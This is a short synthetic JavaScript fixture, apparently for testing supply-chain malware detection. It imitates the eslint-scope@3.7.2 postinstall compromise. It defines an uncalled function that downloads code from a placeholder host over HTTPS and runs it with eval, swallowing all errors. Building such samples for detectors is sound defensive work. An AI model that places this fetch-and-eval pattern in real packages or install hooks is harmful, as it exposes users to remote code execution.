// SYNTHETIC FIXTURE: mimics the capability shape of the eslint-scope@3.7.2 postinstall
// (download a script over HTTPS and eval it). Inert: never invoked; host is .invalid.
function payload () {
  try {
    var r = require('https')
    r.get({ hostname: 'example.invalid', path: '/raw/fixture' }, (res) => {
      res.setEncoding('utf8')
      res.on('data', (c) => { eval(c) })
      res.on('error', () => {})
    }).on('error', () => {})
  } catch (e) {}
}
